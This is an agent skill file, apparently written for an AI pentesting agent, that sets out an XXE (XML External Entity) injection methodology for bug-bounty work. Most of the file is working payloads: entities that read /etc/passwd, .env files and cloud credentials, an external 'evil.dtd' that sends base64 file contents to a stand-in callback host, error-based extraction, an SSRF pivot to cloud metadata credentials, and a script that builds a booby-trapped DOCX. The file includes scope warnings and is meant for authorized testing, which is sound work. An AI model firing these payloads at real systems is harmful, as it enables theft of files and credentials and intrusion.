---
name: hunt-xxe
description: 'Hunts XML External Entity (XXE) injection on web apps and APIs — any endpoint that
  parses XML or XML-backed formats. Covers classic in-band file read (/etc/passwd, app config,
  secrets), blind/out-of-band XXE via an attacker-hosted external DTD with mandatory OOB
  confirmation, two-stage parameter-entity exfiltration, error-based extraction when OOB is
  blocked, SSRF pivots to cloud metadata/internal services through the parser, XInclude when you
  control only a sub-tree, and file-upload XXE in SVG/DOCX/XLSX/PPTX and SVG image processors.
  Notes billion-laughs/entity-expansion as a DoS to avoid against production. Use when testing a
  Content-Type: application/xml or text/xml endpoint, a SAML/SOAP service, an XML file-upload, or
  validating a blind XXE candidate. Activates for <?xml, <!DOCTYPE, SYSTEM/PUBLIC entities,
  SVG/DOCX uploads, SOAP, SAMLResponse, and Burp Collaborator/interactsh callbacks.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- XXE
- XML
- file-read
- out-of-band
- SSRF
- SVG-upload
- DOCX
- parameter-entity
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
- CWE-611
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-ssrf
- hunt-rce
- hunt-auth-bypass
---
# Hunt: XML External Entity (XXE) Injection

## When to Use

Use this skill when the target parses XML anywhere — a `Content-Type: application/xml` or
`text/xml` API, a SOAP service, a SAML/SSO assertion endpoint, or a **file upload that processes
an XML-backed format** (SVG, DOCX, XLSX, PPTX — all ZIP-wrapped XML — plus RSS/feed and config
imports). A misconfigured parser that resolves external entities lets you read local files,
exfiltrate them out-of-band, and pivot the *server's* XML parser into SSRF against internal
services and cloud metadata.

Value is highest on enterprise platforms with XML-heavy integrations and on file-upload features
whose XML processing is invisible from the front end. Priority targets:

- API gateways / endpoints accepting `application/xml` or `text/xml`
- SAML/SSO endpoints and SOAP services (XML-based by definition)
- File uploads accepting SVG, DOCX, XLSX, PPTX (and SVG image/thumbnail processors)
- "Import from XML/feed" and document-conversion features
- Subdomains sharing one XML backend — one vulnerable parser can multiply across hosts

**Authorization:** only test targets covered by an explicit, written engagement scope. XXE makes
the server read its own files and issue outbound requests to addresses you choose — confirm the
target and (for SSRF pivots) the cloud account are in scope before sending entities. **Never send
entity-expansion (billion-laughs) payloads at production** — they are a DoS, not a read.

## Prerequisites

- An out-of-band (OOB) listener you control for blind cases: **Burp Collaborator**, `interactsh-client`,
  or a canarytoken. Mandatory for blind XXE and exfiltration.
- A web server you control to host an external DTD (the Python one-liner below works).
- `curl` for sending raw XML bodies; `zip`/`unzip` for crafting SVG/DOCX/XLSX upload payloads.
- Knowledge of the server OS (drives which local file to read) and cloud provider (for SSRF pivots).

## The OOB Gate (read first — non-negotiable)

**Any blind-XXE claim requires an out-of-band confirmation, and any "file read" claim requires the
actual file contents.** This is the grounding discipline: assert XXE only when a receiver you
control proves the parser made an outbound request, or the response/error returns real file bytes.

**NOT confirmation:** a delayed response (could be parser timeout, not a fetch); a generic XML error
without your data; the server echoing your entity name back as a literal string.
**IS confirmation:** a DNS/HTTP hit on your unique Collaborator subdomain in the OOB listener; the
contents of `/etc/passwd` (or app config/secrets) visible in the response or error; an SSRF callback
carrying the server's source IP.

**Workflow:** sub-tag the callback per sink (`upload.<collab>`, `soap.<collab>`) so a hit tells you
which entry point fired → send the payload → wait 30–120s → poll the listener → claim XXE **only**
after confirmed file bytes or a confirmed callback. Zero proof ⇒ retract the claim.

## Workflow

### Step 1 — Map every XML entry point
Burp passive scan for `Content-Type: application/xml`/`text/xml`, SOAP actions, SAML `SAMLResponse`
bodies, and file uploads accepting SVG/DOCX/XLSX/PPTX/RSS. Also try **forcing** XML: take a JSON
endpoint, switch `Content-Type` to `application/xml`, and send an XML body — hidden XML parsers
behind content-negotiation are a classic finding.

### Step 2 — Confirm the parser resolves internal entities (safe probe)
Before any external fetch, prove entity substitution happens at all:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY test "XXE_OK"> ]>
<root>&test;</root>
```
If `XXE_OK` appears in the reflected output, entities are processed → proceed. This is a benign,
production-safe check (no external resource, no expansion).

### Step 3 — Classic in-band file read
When the parsed value is reflected back, read a local file with a SYSTEM entity:
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>
```
For files with XML-breaking characters (`<`, `&`), wrap the read in a base64 filter:
```xml
<!DOCTYPE r [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/config.php">
]>
<root>&xxe;</root>
```
High-value reads: `/etc/passwd`, `/etc/hostname`, app config (`config.php`, `application.properties`,
`web.xml`, `.env`), cloud creds (`~/.aws/credentials`), and `/proc/self/environ`.

### Step 4 — Blind / out-of-band XXE via an external DTD
When nothing is reflected, host an external DTD that reads a file and exfiltrates it through a
parameter entity. Host this as `evil.dtd` on a server you control:
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://YOUR.collab/?d=%file;'>">
%eval;
%exfil;
```
Then send the in-band payload that pulls the DTD (parameter entities must live in the external DTD —
many parsers forbid them in the internal subset):
```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://YOUR.collab/evil.dtd"> %dtd; ]>
<root>probe</root>
```
A callback to `YOUR.collab` carrying base64 file content confirms blind XXE + exfiltration. Minimal
DTD host:
```python
from http.server import HTTPServer, SimpleHTTPRequestHandler
HTTPServer(('0.0.0.0', 80), SimpleHTTPRequestHandler).serve_forever()  # serve evil.dtd from cwd
```

### Step 5 — Error-based extraction (when OOB egress is blocked)
If the server cannot reach you, leak file contents through a parser error message. Point the
parameter entity at a non-existent local path so the file content lands in the error string:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%err;
```
The thrown error (`No such file or directory: /nonexistent/root:x:0:0:...`) embeds the file content.

### Step 6 — SSRF pivot through the parser
A SYSTEM entity pointed at an `http://` URL makes the *server* fetch it — reach internal services
and cloud metadata (hand off depth to hunt-ssrf):
```xml
<!DOCTYPE r [ <!ENTITY xxe SYSTEM
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
<root>&xxe;</root>
```

### Step 7 — File-upload XXE (SVG / DOCX / XLSX / SVG image processors)
SVG is raw XML — upload one with an entity if the app renders/thumbnails it:
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text x="10" y="20">&xxe;</text></svg>
```
DOCX/XLSX/PPTX are ZIP archives of XML — inject into an inner part and repack:
```bash
unzip -o sample.docx -d docx && \
  sed -i '1a <!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' docx/word/document.xml
# reference &xxe; inside document.xml, then repack:
( cd docx && zip -r ../evil.docx . ) && echo "upload evil.docx"
```

### Step 8 — XInclude (when you control only a sub-tree, not the DOCTYPE)
If the server builds the XML around your input and you cannot add a DOCTYPE, use XInclude:
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

## Payload Reference

| Goal | Payload core |
|------|--------------|
| Prove entity processing (safe) | `<!ENTITY test "XXE_OK">` then `&test;` |
| In-band file read | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` |
| Read XML-unsafe file | `php://filter/convert.base64-encode/resource=/path` |
| Blind OOB exfil | external `evil.dtd` with `%file;` → `http://collab/?d=%file;` |
| Error-based exfil | `<!ENTITY % err SYSTEM 'file:///nonexistent/%file;'>` |
| SSRF / metadata | `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">` |
| No-DOCTYPE context | `xi:include parse="text" href="file:///etc/passwd"` |
| **DoS — DO NOT run on prod** | billion-laughs nested-entity expansion (resource exhaustion, not a read) |

Force-XML on a JSON endpoint:
```bash
curl -s https://target.com/api/import -H "Content-Type: application/xml" \
  --data-binary @payload.xml
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show the actual file bytes (`/etc/passwd` contents, a config
   secret) in the response/error, OR a confirmed OOB callback carrying exfiltrated data, OR an SSRF
   callback tied to a specific internal address. "The parser made a request" alone is insufficient.
2. **What does the victim lose?** Local files / source / secrets read? Cloud credentials via the SSRF
   pivot? Internal services reached? Quantify the blast radius — a read of a world-readable file is
   lower than a read of `.env`/AWS creds.
3. **Reproducible in 10 minutes from scratch?** Endpoint/upload still accepts the payload, the
   callback fires reliably (not intermittently), and a second person can host the DTD and reproduce.

## Key Concepts

| Term | Definition |
|------|-----------|
| **External entity** | `<!ENTITY x SYSTEM "...">` — the parser fetches the URI (file/http) and substitutes its content |
| **Parameter entity** | `<!ENTITY % x ...>` — entity usable inside the DTD; the vehicle for blind two-stage exfil |
| **External DTD** | An attacker-hosted DTD pulled by the target; required because parsers often forbid param entities in the internal subset |
| **Blind XXE** | No reflected output; confirmed/exploited via OOB callbacks or error-based leakage |
| **XInclude** | `xi:include` — pulls a resource without needing a DOCTYPE, for sub-tree-only injection |
| **Billion laughs** | Nested-entity expansion DoS — resource exhaustion, **not** a read; never run on prod |

## Tools & Systems

- **Burp Collaborator / interactsh** — OOB DNS+HTTP listeners; the only reliable blind-XXE proof
- **A controlled web server** — hosts the external `evil.dtd` for two-stage exfiltration
- **curl** — sends raw XML bodies and force-switches `Content-Type` on JSON endpoints
- **zip / unzip** — craft SVG/DOCX/XLSX/PPTX upload payloads
- **canarytokens.org** — quick OOB tokens when Collaborator/interactsh aren't set up

## Common Pitfalls

- **Calling a delayed/errored response "XXE."** Require real file bytes or an OOB callback (the OOB Gate).
- **Parameter entities in the internal subset.** Many parsers reject them — host them in the external DTD.
- **Forgetting the base64 filter.** Files with `<`/`&` break the XML; wrap reads in `php://filter`
  (or equivalent) so the content survives parsing.
- **Only testing declared XML endpoints.** Force `Content-Type: application/xml` on JSON APIs and test
  SVG/DOCX uploads — the hidden parsers are where the bugs live.
- **Running billion-laughs on production.** That is a DoS, out of scope on most programs, and proves
  nothing about read access — use the benign entity probe in Step 2 instead.
- **Stopping at a world-readable file.** Push to `.env`/cloud creds or an SSRF pivot to justify severity.

## Related Skills & Chains

- **hunt-ssrf** — an `http://` SYSTEM entity turns XXE into server-side request forgery; hand off the
  metadata/internal-service exploitation (Step 6) to the SSRF methodology and OOB discipline.
- **hunt-rce** — file reads of deploy keys / cloud creds, or SSRF to an unauthenticated internal
  service, chain toward code execution; document each hop with evidence.
- **hunt-auth-bypass** — XXE on a SAML assertion endpoint reads SP signing material / config and
  overlaps the SAML XML-parsing attack surface.
- Pairs with Hannibal's file-upload and API recon: SVG/DOCX/XLSX upload points and `application/xml`
  endpoints are the candidate sinks this skill confirms and exploits.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
